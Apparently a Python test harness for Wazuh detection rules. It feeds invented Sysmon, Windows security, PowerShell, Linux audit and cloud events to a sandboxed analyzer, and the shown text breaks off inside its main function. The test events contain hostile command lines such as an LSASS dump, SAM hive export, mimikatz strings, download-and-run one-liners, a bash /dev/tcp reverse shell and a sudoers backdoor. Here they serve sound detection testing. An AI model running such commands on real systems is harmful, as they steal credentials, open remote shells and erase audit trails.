#!/usr/bin/env python3
"""Loads all rules into a throw away copy of Wazuh and sends self made events through the real wazuh-analysisd.
usage: sudo python3 run_tests.py [folder of Wazuh, standard /var/ossec]
Nothing in the real Wazuh is changed and no network port is opened. Every event here is invented."""
import glob, json, os, pwd, shutil, signal, socket, struct, subprocess, sys, tempfile, threading, time
W = os.path.realpath(sys.argv[1] if len(sys.argv) > 1 else "/var/ossec"); HERE = os.path.dirname(os.path.abspath(__file__)); TOP = os.path.dirname(HERE)
SYS32 = "C:\\Windows\\System32\\"; PSH = SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"
SM, SEC, PS = "Microsoft-Windows-Sysmon", "Microsoft-Windows-Security-Auditing", "Microsoft-Windows-PowerShell"
x = lambda s: str(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def win(prov, chan, eid, level="4", kw="0x8000000000000000", **d):
    e = "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='%s'/><EventID>%d</EventID><Level>%s</Level><Task>0</Task><Keywords>%s</Keywords><TimeCreated SystemTime='2026-01-05T10:00:00.0000000Z'/><EventRecordID>1</EventRecordID><Channel>%s</Channel><Computer>pc1</Computer><Security/></System><EventData>%s</EventData></Event>" % (
        prov, eid, level, kw, chan, "".join("<Data Name='%s'>%s</Data>" % (k, x(v)) for k, v in d.items()))
    return "f:[%03d] (pc) any->EventChannel:" % 1 + json.dumps({"Event": e}, separators=(",", ":"))


sysmon = lambda eid, **d: win(SM, SM + "/Operational", eid, **d)
proc = lambda img, cmd, parent=SYS32 + "cmd.exe", **k: sysmon(1, UtcTime="2026-01-05 10:00:00.000", Image=img, CommandLine=cmd, User="PC1\\anna", ParentImage=parent, ParentCommandLine="x", **k)
sec = lambda eid, **d: win(SEC, "Security", eid, level="0", kw="0x8020000000000000", **d)
script = lambda t: win(PS, PS + "/Operational", 4104, level="5", MessageNumber="1", MessageTotal="1", ScriptBlockText=t, ScriptBlockId="1", Path="")
lin = lambda l, f="/var/log/syslog": "1:[001] (web1) any->%s:%s" % (f, l)
smlin = lambda eid, **d: lin("Jan  5 10:00:00 web1 sysmon: <Event><System><Provider Name=\"Linux-Sysmon\" Guid=\"{0}\"/><EventID>%d</EventID></System><EventData>%s</EventData></Event>" % (eid, "".join('<Data Name="%s">%s</Data>' % (k, x(v)) for k, v in d.items())))
lproc = lambda img, cmd, parent="/usr/bin/bash": smlin(1, Image=img, CommandLine=cmd, CurrentDirectory="/", User="root", ParentImage=parent, ParentCommandLine="x")
js = lambda o: lin(json.dumps(o), "x.json")
aws = lambda name, **k: js({"integration": "aws", "aws": dict(eventName=name, source="cloudtrail", eventSource="cloudtrail.amazonaws.com", awsRegion="eu-central-1", **k)})
ev = lambda eid, **d: sysmon(eid, UtcTime="2026-01-05 10:00:00.000", **d)
aud = lambda l: lin(l, "/var/log/audit/audit.log")
DESK = "C:\\Users\\anna\\Desktop\\a.exe"
APPS = "C:\\Users\\anna\\AppData\\Local\\"
second = lambda e: e.replace("[001]", "[002]", 1)
# (name, event, number of the rule block that must answer; None: no alarm of level 7 or higher; an int above 60000: exactly this rule; a fourth value: exactly this level)
T = [
 ("LSASS dump with comsvcs", proc(SYS32 + "rundll32.exe", "rundll32.exe C:\\windows\\system32\\comsvcs.dll, MiniDump 712 C:\\t\\x.bin full"), 1),
 ("rundll32 opens printer settings", proc(SYS32 + "rundll32.exe", "rundll32.exe printui.dll,PrintUIEntry /il", SYS32 + "control.exe"), None),
 ("reg save of the SAM hive", proc(SYS32 + "reg.exe", "reg save HKLM\\SAM C:\\t\\s.hiv"), 2),
 ("reg query of a program setting", proc(SYS32 + "reg.exe", "reg query HKLM\\Software\\Vendor /v Version"), None),
 ("copy of the domain database", proc(SYS32 + "ntdsutil.exe", 'ntdsutil "ac i ntds" "ifm" "create full c:\\t" q q'), 3),
 ("mimikatz words", script("privilege::debug ; sekurlsa::logonpasswords"), 5),
 ("PowerShell loads and runs", script("IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.7/a')"), 21),
 ("PowerShell lists files", script("Get-ChildItem C:\\Reports | Sort-Object Length"), None),
 ("PowerShell with encoded command", proc(PSH, "powershell.exe -nop -w hidden -enc VwByAGkAdABlAC0ASABvAHMAdAAgAGgAZQBsAGwAbwAgAHcAbwByAGwAZAAgAGgAZQBsAGwAbwA="), 20),
 ("certutil fetches a file", proc(SYS32 + "certutil.exe", "certutil -urlcache -split -f http://192.0.2.7/a.txt a.exe"), 40),
 ("certutil shows a certificate", proc(SYS32 + "certutil.exe", "certutil -dump mycert.cer"), None),
 ("mshta runs a page from the network", proc(SYS32 + "mshta.exe", "mshta.exe http://192.0.2.7/a.hta"), 41),
 ("regsvr32 loads a script", proc(SYS32 + "regsvr32.exe", "regsvr32 /s /n /u /i:http://192.0.2.7/a.sct scrobj.dll"), 42),
 ("msiexec from the network", proc(SYS32 + "msiexec.exe", "msiexec /q /i http://192.0.2.7/a.msi"), 46),
 ("msiexec registers a library of an installed program", proc(SYS32 + "msiexec.exe", '"C:\\Windows\\System32\\MsiExec.exe" /Y "C:\\Program Files\\Vendor\\part.dll"', SYS32 + "msiexec.exe"), None),
 ("Word starts PowerShell", proc(PSH, "powershell -file x", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"), 51),
 ("web server starts a shell", proc(SYS32 + "cmd.exe", "cmd.exe /c whoami", SYS32 + "inetsrv\\w3wp.exe"), 52),
 ("scheduled task with a script", proc(SYS32 + "schtasks.exe", "schtasks /create /sc minute /mo 5 /tn upd /tr \"powershell -w hidden -f C:\\Users\\Public\\a.ps1\""), 70),
 ("list of the tasks", proc(SYS32 + "schtasks.exe", "schtasks /query"), None),
 ("autostart entry to a script", sysmon(13, EventType="SetValue", UtcTime="2026-01-05 10:00:00.000", Image=SYS32 + "reg.exe", TargetObject="HKU\\S-1-5-21-1-1-1-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd", Details="C:\\Users\\anna\\AppData\\Roaming\\upd.exe"), 74),
 ("autostart entry of an installed program", sysmon(13, EventType="SetValue", UtcTime="2026-01-05 10:00:00.000", Image="C:\\Program Files\\Vendor\\setup.exe", TargetObject="HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Vendor", Details="C:\\Program Files\\Vendor\\tray.exe"), None),
 ("Defender gets an exception", proc(PSH, "powershell Add-MpPreference -ExclusionPath C:\\t"), 90),
 ("event log is cleared", proc(SYS32 + "wevtutil.exe", "wevtutil cl Security"), 92),
 ("event log is moved to another file", proc(SYS32 + "wevtutil.exe", "wevtutil set-log Security /logfilename:C:\\t\\x.evtx"), 92),
 ("a program calls itself Word and starts a shell", proc(SYS32 + "cmd.exe", "cmd.exe /c dir", "C:\\Users\\anna\\winword.exe"), 51),
 ("an attacker copies the first command of Ansible", proc(PSH, "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Unrestricted -EncodedCommand JgBjAGgAYwBwAC4AYwBvAG0AIAA2ADUAMAAwADEAOwBhAC4AZQB4AGUA"), 254, 5),
 ("the same as child of remote management", proc(PSH, "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Unrestricted -EncodedCommand JgBjAGgAYwBwAC4AYwBvAG0AIAA2ADUAMAAwADEAOwBhAC4AZQB4AGUA", SYS32 + "wsmprovhost.exe"), (254, 264), 5),
 ("an attacker copies the start script of Amazon", proc(PSH, "powershell.exe -WindowStyle Hidden -NoProfile -ExecutionPolicy Bypass -c a.exe; C:\\ProgramData\\Amazon\\EC2-Windows\\Launch\\Module\\Ec2Launch.psd1"), 256, 5),
 ("a script writes the name of Amazon into a remark", script("Register-ScheduledTask -TaskName a -Action $b # Amazon.com, Inc"), 260, 5),
 ("event log is read", proc(SYS32 + "wevtutil.exe", "wevtutil qe System /c:5 /f:text"), None),
 ("shadow copies are deleted", proc(SYS32 + "vssadmin.exe", "vssadmin delete shadows /all /quiet"), 96),
 ("shadow copies, from the security log", sec(4688, NewProcessName=SYS32 + "vssadmin.exe", CommandLine="vssadmin delete shadows /all /quiet", ParentProcessName=SYS32 + "cmd.exe", SubjectUserName="anna"), 96),
 ("Notepad", proc(SYS32 + "notepad.exe", "notepad.exe C:\\Users\\anna\\list.txt", "C:\\Windows\\explorer.exe"), None),
 ("reverse shell on Linux", lproc("/usr/bin/bash", "bash -c bash -i >& /dev/tcp/192.0.2.7/4444 0>&1"), 150),
 ("package update on Linux", lproc("/usr/bin/apt-get", "apt-get -y upgrade"), None),
 ("SSH client on Linux", lproc("/usr/bin/ssh", "ssh backup@192.0.2.9 uptime"), None),
 ("new entry in sudoers by hand", lproc("/usr/bin/bash", "bash -c echo 'eve ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers"), 152),
 ("sudoers of the package tool", smlin(11, Image="/usr/bin/dpkg", TargetFilename="/etc/sudoers.dpkg-new", User="root"), None),
 ("preload file is written", smlin(11, Image="/usr/bin/bash", TargetFilename="/etc/ld.so.preload", User="root"), 156),
 ("download straight into a shell", lproc("/usr/bin/bash", "bash -c curl -s http://192.0.2.7/a.sh | bash"), 163),
 ("download into a file", lproc("/usr/bin/curl", "curl -o page.html https://www.example.org/"), None),
 ("Apache starts a shell", lproc("/usr/bin/dash", "sh -c id", "/usr/sbin/apache2"), 165),
 ("nightly clean up by cron", lproc("/usr/bin/find", "find /var/cache/man -type f -name *.gz -atime +6 -delete", "/usr/sbin/cron"), None),
 ("AWS trail is deleted", aws("DeleteTrail", requestParameters={"name": "main"}), 200),
 ("AWS trail, refused call", aws("DeleteTrail", errorCode="AccessDenied"), None),
 ("AWS bucket for everyone", aws("PutBucketPolicy", requestParameters={"bucketPolicy": {"Statement": [{"Effect": "Allow", "Principal": "*"}]}}), 203),
 ("mailbox rights in Microsoft 365", js({"integration": "office365", "office365": {"Operation": "Add-MailboxPermission", "UserId": "a@example.org", "Subscription": "Audit.Exchange"}}), 231),
 ("file is read in Microsoft 365", js({"integration": "office365", "office365": {"Operation": "FileAccessed", "UserId": "a@example.org", "Subscription": "Audit.SharePoint"}}), None),
 ("AWS list of machines", aws("DescribeInstances"), None),
 ("Explorer is opened for a look", sysmon(10, UtcTime="2026-01-05 10:00:00.000", SourceImage="C:\\Program Files\\Vendor\\tool.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x1400"), 119904),
 ("Explorer is opened with write rights", sysmon(10, UtcTime="2026-01-05 10:00:00.000", SourceImage="C:\\Users\\anna\\x.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x1fffff"), 92910),
 ("json file in the temporary folder", sysmon(11, UtcTime="2026-01-05 10:00:00.000", Image="C:\\Program Files\\Browser\\b.exe", TargetFilename="C:\\Users\\anna\\AppData\\Local\\Temp\\1\\manifest.json"), 119902),
 ("Word writes a program into the temporary folder", sysmon(11, UtcTime="2026-01-05 10:00:00.000", Image="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", TargetFilename="C:\\Users\\anna\\AppData\\Local\\Temp\\a.exe"), 119900),
 ("Sysmon opens Explorer", sysmon(10, UtcTime="2026-01-05 10:00:00.000", SourceImage="C:\\Windows\\Sysmon64.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x1fffff"), 119906),
 ("a program in a user folder takes the name of Sysmon", sysmon(10, UtcTime="2026-01-05 10:00:00.000", SourceImage="C:\\Users\\anna\\Sysmon64.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x1fffff"), 92910),
 ("a program in a self made Windows folder on another drive", sysmon(10, UtcTime="2026-01-05 10:00:00.000", SourceImage="D:\\Windows\\System32\\svchost.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x1fffff"), 92910),
 ("a program wants to start others in the name of Explorer", sysmon(10, UtcTime="2026-01-05 10:00:00.000", SourceImage="C:\\Users\\anna\\x.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x1080"), 92910),
 ("PowerShell tests the script policy", sysmon(11, UtcTime="2026-01-05 10:00:00.000", Image=PSH, TargetFilename="C:\\Users\\anna\\AppData\\Local\\Temp\\__PSScriptPolicyTest_abcd1234.xyz.ps1"), 119903),
 ("another program writes a file with that name", sysmon(11, UtcTime="2026-01-05 10:00:00.000", Image="C:\\Users\\anna\\x.exe", TargetFilename="C:\\Users\\anna\\AppData\\Local\\Temp\\__PSScriptPolicyTest_abcd1234.xyz.ps1"), 92213),
 ("script file .jse is not taken for harmless", sysmon(11, UtcTime="2026-01-05 10:00:00.000", Image="C:\\Program Files\\Browser\\b.exe", TargetFilename="C:\\Users\\anna\\AppData\\Local\\Temp\\a.jse"), 119901),
 ("Mimikatz words in a command line", proc("C:\\t\\a.exe", "a.exe token::elevate lsadump::secrets"), 5),
 ("Python with a warning filter", proc("C:\\Program Files\\Python\\python.exe", "python.exe -W ignore::DeprecationWarning a.py"), None),
 ("rundll32 as an installer uses it", proc(SYS32 + "rundll32.exe", "rundll32.exe \"C:\\Windows\\Installer\\MSI12AB.tmp\",zzzzInvokeManagedCustomActionOutOfProc SfxCA_1", SYS32 + "msiexec.exe"), None),
 ("Word prints", proc("C:\\Windows\\splwow64.exe", "splwow64.exe 8192", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"), None),
 ("Windows Update sets audit entries", sec(4907, SubjectUserName="PC1$", ObjectName="C:\\Windows\\a.dll", ProcessName="C:\\Windows\\WinSxS\\amd64_x\\TiWorker.exe"), 119907),
 ("audit policy is changed", sec(4719, SubjectUserName="anna", CategoryId="1"), 60112),
 # version 3: holes closed
 ("password tool with the name of Python", proc("C:\\Users\\anna\\python.exe", "python.exe privilege::debug sekurlsa::logonpasswords exit"), 5),
 ("password tool with the name of Perl, other module", proc("C:\\Users\\anna\\perl.exe", "perl.exe lsadump::dcsync /user:x"), 5),
 ("Rust test, noted only", proc("C:\\Users\\anna\\.cargo\\bin\\cargo.exe", "cargo.exe test parser::numbers"), 269, 5),
 ("file with an unknown last ending in the temporary folder", ev(11, Image="C:\\Program Files\\Browser\\b.exe", TargetFilename="C:\\Users\\anna\\AppData\\Local\\Temp\\1\\a.exe.xyz"), 119914),
 ("PowerShell policy test file is run", proc(PSH, "powershell.exe -File C:\\Users\\anna\\AppData\\Local\\Temp\\__PSScriptPolicyTest_abcd1234.xyz.ps1"), 85),
 ("LSASS is opened by a copy of a known tool", ev(10, SourceImage="C:\\Users\\anna\\procexp64.exe", TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1fffff"), 18, 12),
 ("the same again within the hour", ev(10, SourceImage="C:\\Users\\anna\\procexp64.exe", TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1fffff"), 19, 5),
 ("LSASS is opened from a folder that only begins like Program Files", ev(10, SourceImage="C:\\Program Files Tools\\a.exe", TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1fffff"), 14),
 ("LSASS is opened by an installed program", ev(10, SourceImage="C:\\Program Files\\Vendor\\a.exe", TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1fffff"), None),
 ("LSASS is opened out of C:\\Windows\\Temp", ev(10, SourceImage="C:\\Windows\\Temp\\a.exe", TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1f1fff"), 14),
 ("Word starts a program in the Zoom folder", proc("C:\\Users\\anna\\AppData\\Roaming\\Zoom\\a.exe", "a.exe", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"), 51),
 ("conhost in a Windows folder on another drive", proc("D:\\Windows\\System32\\conhost.exe", "conhost.exe x"), 56),
 ("svchost where it belongs", proc(SYS32 + "svchost.exe", "svchost.exe -k netsvcs", SYS32 + "services.exe"), None),
 ("thread from a path with the words unknown process", ev(8, SourceImage="C:\\t\\unknown process\\a.exe", TargetImage=SYS32 + "notepad.exe", StartFunction="x"), 98),
 ("process is replaced, folder begins like Program Files", ev(25, Image="C:\\Program Files Tools\\a.exe", Type="Image is replaced"), 98),
 ("autostart place is changed by a program with the name svchost", ev(13, EventType="SetValue", Image="C:\\Users\\anna\\svchost.exe", TargetObject="HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell", Details="a.exe"), 75),
 ("the real svchost changes it", ev(13, EventType="SetValue", Image=SYS32 + "svchost.exe", TargetObject="HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell", Details="explorer.exe"), None),
 ("thread in a browser by a program with the name chrome", ev(8, SourceImage="C:\\Users\\anna\\chrome.exe", TargetImage="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", StartFunction="x"), (98, 139)),
 ("name question to a chat service by a program with the name chrome", ev(22, Image="C:\\t\\chrome.exe", QueryName="api.telegram.org", QueryStatus="0"), 125),
 ("start file on Linux by a program with the name dpkg", smlin(11, Image="/tmp/dpkg", TargetFilename="/etc/systemd/system/a.service", User="root"), 155),
 ("start file on Linux by Python, noted only", smlin(11, Image="/usr/bin/python3", TargetFilename="/etc/systemd/system/a.service", User="root"), 274, 5),
 ("Process Explorer in Program Files", ev(10, SourceImage="C:\\Program Files\\Tools\\procexp64.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x1fffff"), 119915),
 ("name of Process Explorer in a user folder", ev(10, SourceImage="C:\\Users\\anna\\procexp64.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x1fffff"), 119917),
 ("the same again within the hour, noted only", ev(10, SourceImage="C:\\Users\\anna\\procexp64.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x1fffff"), 119916),
 ("the same name with other rights stays loud", ev(10, SourceImage="C:\\Users\\anna\\procexp64.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x147a"), 92910),
 # version 3: new rules
 ("program on the desktop calls out", ev(3, Image=DESK, Initiated="true", DestinationIp="192.0.2.7", DestinationPort="443"), 35),
 ("program on the desktop asks for a name", ev(22, Image=DESK, QueryName="www.example.org", QueryStatus="0"), 35),
 ("installed program calls out", ev(3, Image="C:\\Program Files\\Vendor\\a.exe", Initiated="true", DestinationIp="192.0.2.7", DestinationPort="443"), None),
 ("program on the desktop loads .NET", ev(7, Image=DESK, ImageLoaded="C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\clr.dll", Signed="true"), 36),
 ("program in the public folder starts a shell", proc(SYS32 + "cmd.exe", "cmd.exe /c dir", "C:\\Users\\Public\\a.exe"), 37),
 ("program on the desktop is started", proc(DESK, "a.exe", "C:\\Windows\\explorer.exe"), 38),
 ("downloaded installer is started by hand", proc("C:\\Users\\anna\\Downloads\\setup.exe", "setup.exe", "C:\\Windows\\explorer.exe"), None),
 ("unsigned library from the desktop", ev(7, Image=SYS32 + "mmc.exe", ImageLoaded="C:\\Users\\anna\\Desktop\\a.dll", Signed="false"), 69),
 ("copy of cmd in a user folder", proc("C:\\Users\\anna\\AppData\\Local\\Vendor\\cmd.exe", "cmd.exe", OriginalFileName="Cmd.Exe"), 57),
 ("cmd where it belongs", proc(SYS32 + "cmd.exe", "cmd.exe", "C:\\Windows\\explorer.exe", OriginalFileName="Cmd.Exe"), None),
 ("Discord in the user profile asks for its server, noted only", ev(22, Image="C:\\Users\\anna\\AppData\\Local\\Discord\\app-1\\Discord.exe", QueryName="discord.com", QueryStatus="0"), 253, 5),
 ("signed library from a program folder", ev(7, Image=SYS32 + "mmc.exe", ImageLoaded="C:\\Program Files\\Vendor\\a.dll", Signed="true"), None),
 ("reg writes a Windows setting", ev(13, EventType="SetValue", Image=SYS32 + "reg.exe", TargetObject="HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Vendor\\a", Details="1"), 89),
 ("start type of another service", win("Service Control Manager", "System", 7040, param1="BITS", param2="auto start", param3="demand start", param4="BITS"), None),
 ("hidden stream", ev(15, Image=SYS32 + "cmd.exe", TargetFilename="C:\\Users\\anna\\a.txt:b.exe", Hash="x", Contents=""), 95),
 ("mark of the web", ev(15, Image="C:\\Program Files\\Browser\\b.exe", TargetFilename="C:\\Users\\anna\\a.txt:Zone.Identifier", Hash="x", Contents=""), None),
 ("script in the system folder", ev(11, Image="C:\\Program Files\\Vendor\\a.exe", TargetFilename=SYS32 + "a.bat"), 146),
 ("PowerShell inside the company", ev(3, Image=PSH, Initiated="true", DestinationIp="10.1.1.7", DestinationPort="5985"), None),
 ("make opens a shell with root rights", smlin(1, Image="/usr/bin/make", CommandLine="make -s --eval=x: -/bin/sh", User="root", ParentImage="/usr/bin/sudo", ParentCommandLine="sudo make -s"), 151),
 ("key files are searched on Linux", lproc("/usr/bin/find", "find / -name id_rsa"), 158),
 ("SSH client calls out on Linux", smlin(3, Image="/usr/bin/ssh", User="root", Protocol="tcp", Initiated="true", SourceIp="10.0.0.1", DestinationIp="192.0.2.7", DestinationPort="22"), None),
 ("dd over a log file", lproc("/usr/bin/dd", "dd if=/dev/zero of=/var/log/syslog bs=1 count=9"), (160, 161)),
 ("audit service of Linux is stopped", aud("type=SERVICE_STOP msg=audit(1767607200.100:58): pid=1 uid=0 auid=4294967295 ses=4294967295 msg='unit=auditd comm=\"systemd\" exe=\"/usr/lib/systemd/systemd\" hostname=? addr=? terminal=? res=success'"), 159),
 # version 3.1: folders of Windows where ordinary users can write are not trusted, one test for each kind of event
 *[("LSASS is opened from " + f, ev(10, SourceImage="C:\\Windows\\" + f + "\\a.exe", TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1fffff"), 14) for f in (
     "Tasks", "tracing", "debug\\WIA", "PLA\\Reports", "Registration\\CRMLog", "servicing\\Packages", "Microsoft.NET\\Framework64\\v4.0.30319\\Temporary ASP.NET Files\\x", "System32\\Tasks", "System32\\spool\\drivers\\color", "System32\\spool\\PRINTERS", "System32\\spool\\SERVERS",
     "System32\\Microsoft\\Crypto\\RSA\\MachineKeys", "System32\\FxsTmp", "System32\\com\\dmp", "System32\\LogFiles\\WMI", "SysWOW64\\Tasks", "SysWOW64\\FxsTmp", "System32\\MICROS~1\\Crypto\\RSA\\MACHIN~1")],
 ("LSASS is opened by a part of Windows", ev(10, SourceImage=SYS32 + "wbem\\x.exe", TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1fffff"), None),
 ("program start: svchost in a folder of the print queue", proc(SYS32 + "spool\\drivers\\color\\conhost.exe", "conhost.exe x"), 56),
 ("the same from the security log", sec(4688, NewProcessName=SYS32 + "spool\\drivers\\color\\conhost.exe", CommandLine="conhost.exe x", ParentProcessName=SYS32 + "cmd.exe", SubjectUserName="anna"), 56),
 ("Word starts a program in the color folder", proc(SYS32 + "spool\\drivers\\color\\a.exe", "a.exe", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"), 51),
 ("built in name: copy of cmd in the folder of the tasks", proc(SYS32 + "Tasks\\cmd.exe", "cmd.exe", OriginalFileName="Cmd.Exe"), 57),
 ("registry: svchost in the folder of the keys", ev(13, EventType="SetValue", Image=SYS32 + "Microsoft\\Crypto\\RSA\\MachineKeys\\svchost.exe", TargetObject="HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell", Details="a.exe"), 75),
 ("registry: Defender is switched off from the color folder", ev(13, EventType="SetValue", Image=SYS32 + "spool\\drivers\\color\\a.exe", TargetObject="HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\DisableAntiSpyware", Details="DWORD (0x00000001)"), 90),
 ("file: PowerShell inside of a program in the folder of the tasks", ev(11, Image=SYS32 + "Tasks\\a.exe", TargetFilename="C:\\t\\__PSScriptPolicyTest_abcd1234.xyz.ps1"), 85),
 ("file: domain database is written into the color folder", ev(11, Image="C:\\t\\a.exe", TargetFilename=SYS32 + "spool\\drivers\\color\\ntds.dit"), 3),
 ("thread from the folder of the tasks", ev(8, SourceImage=SYS32 + "Tasks\\a.exe", TargetImage=SYS32 + "notepad.exe", StartFunction="x"), 98),
 ("process in a folder of the servicing is replaced", ev(25, Image="C:\\Windows\\servicing\\Sessions\\a.exe", Type="Image is replaced"), 98),
 ("name question by svchost in the color folder", ev(22, Image=SYS32 + "spool\\drivers\\color\\svchost.exe", QueryName="api.telegram.org", QueryStatus="0"), 125),
 ("file access by svchost in the folder of the tasks", sec(4663, SubjectUserName="anna", ObjectName="C:\\Users\\anna\\.aws\\credentials", ProcessName=SYS32 + "Tasks\\svchost.exe"), 15),
 ("script in the folder of the tasks", proc(SYS32 + "wscript.exe", "wscript.exe C:\\Windows\\System32\\Tasks\\a.vbs"), 28),
 ("Windows Installer unregisters a library in the color folder", proc(SYS32 + "msiexec.exe", "msiexec.exe /z C:\\Windows\\System32\\spool\\drivers\\color\\a.dll"), 46),
 # version 3.1: browser and chat folders in the user profile only with the known file name
 ("passwords are read by a foreign program in the Chrome folder", sec(4663, SubjectUserName="anna", ObjectName="C:\\Users\\anna\\.aws\\credentials", ProcessName=APPS + "Google\\Chrome\\Application\\a.exe"), 15),
 ("Chrome in the user profile reads them, noted only", sec(4663, SubjectUserName="anna", ObjectName="C:\\Users\\anna\\.aws\\credentials", ProcessName=APPS + "Google\\Chrome\\Application\\chrome.exe"), 253, 5),
 ("COM entry by a foreign program in the Teams folder", ev(13, EventType="SetValue", Image=APPS + "Microsoft\\Teams\\a.exe", TargetObject="HKU\\S-1-5-21-1_Classes\\CLSID\\{a}\\InprocServer32\\(Default)", Details="C:\\Users\\Public\\a.dll"), 78),
 ("AnyDesk question by a foreign program in the Discord folder", ev(22, Image=APPS + "Discord\\a.exe", QueryName="boot.anydesk.com", QueryStatus="0"), 114),
 ("Telegram question by a foreign program in the Slack folder", ev(22, Image=APPS + "slack\\a.exe", QueryName="api.telegram.org", QueryStatus="0"), 125),
 ("Telegram address on the command line, Discord folder", proc(APPS + "Discord\\a.exe", "a.exe https://api.telegram.org/bot1"), 125),
 ("the same from the security log", sec(4688, NewProcessName=APPS + "Discord\\a.exe", CommandLine="a.exe https://api.telegram.org/bot1", ParentProcessName=SYS32 + "cmd.exe", SubjectUserName="anna"), 125),
 ("thread in a browser from the Chrome folder", ev(8, SourceImage=APPS + "Google\\Chrome\\Application\\a.exe", TargetImage="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", StartFunction="x"), (98, 139)),
 # version 3.1: names alone
 ("command with two colons by a program with the name of Ruby", proc("C:\\Users\\anna\\ruby.exe", "ruby.exe abcdef::numbers"), 5),
 ("the same from the security log", sec(4688, NewProcessName="C:\\Users\\anna\\ruby.exe", CommandLine="ruby.exe abcdef::numbers", ParentProcessName=SYS32 + "cmd.exe", SubjectUserName="anna"), 5),
 ("Ruby in its usual folder, noted only", proc("C:\\Ruby33-x64\\bin\\ruby.exe", "ruby.exe abcdef::numbers"), 269, 5),
 ("proxy is set by a program with the name setup in the public folder", ev(13, EventType="SetValue", Image="C:\\Users\\Public\\setup.exe", TargetObject="HKU\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings\\ProxyEnable", Details="1"), 94),
 ("the same by a downloaded installer, noted only", ev(13, EventType="SetValue", Image="C:\\Users\\anna\\Downloads\\setup.exe", TargetObject="HKU\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings\\ProxyEnable", Details="1"), 272, 5),
 ("PsExec with the name of ProcDump", proc("C:\\t\\procdump.exe", "procdump.exe", OriginalFileName="psexec.c"), 57),
 ("PsExec under its own name, noted only", proc("C:\\t\\PsExec.exe", "PsExec.exe", OriginalFileName="psexec.c"), 39, 5),
 ("key of root is written by a program with the name sshd", smlin(11, Image="/tmp/sshd", TargetFilename="/root/.ssh/authorized_keys", User="root"), 157),
 ("the real cloud-init writes it", smlin(11, Image="/usr/bin/cloud-init", TargetFilename="/root/.ssh/authorized_keys", User="root"), None),
 ("key of a user is written by a program with the name sshd", smlin(11, Image="/tmp/sshd", TargetFilename="/home/anna/.ssh/authorized_keys", User="root"), 172, 6),
 ("login module is written by a program with the name rpm", smlin(11, Image="/tmp/rpm", TargetFilename="/lib/security/pam_a.so", User="root"), 170),
 # version 3.1: the quiet hour counts for each computer and each path
 ("LSASS, same program on a second computer", second(ev(10, SourceImage="C:\\Users\\anna\\procexp64.exe", TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1fffff")), 18, 12),
 ("LSASS, second computer again", second(ev(10, SourceImage="C:\\Users\\anna\\procexp64.exe", TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1fffff")), 19, 5),
 ("LSASS, first computer, other path", ev(10, SourceImage="C:\\t\\procexp64.exe", TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1fffff"), 18, 12),
 ("LSASS, first computer a third time", ev(10, SourceImage="C:\\Users\\anna\\procexp64.exe", TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1fffff"), 19, 5),
 ("Explorer, same program on a second computer", second(ev(10, SourceImage="C:\\Users\\anna\\procexp64.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x1fffff")), 119917),
 ("Explorer, second computer again", second(ev(10, SourceImage="C:\\Users\\anna\\procexp64.exe", TargetImage="C:\\Windows\\Explorer.EXE", GrantedAccess="0x1fffff")), 119916),
]


def main():
    if os.getuid(): raise SystemExit("please run as root")
    if "--inside" not in sys.argv:            # own view of the file system, so that nothing here can reach the real Wazuh
        raise SystemExit(subprocess.call(["unshare", "-m", sys.executable, os.path.abspath(__file__), W, "--inside"]))
    t = tempfile.mkdtemp(prefix="rules-test-"); h = t + "/w"; procs = []; os.chmod(t, 0o755)
    try:
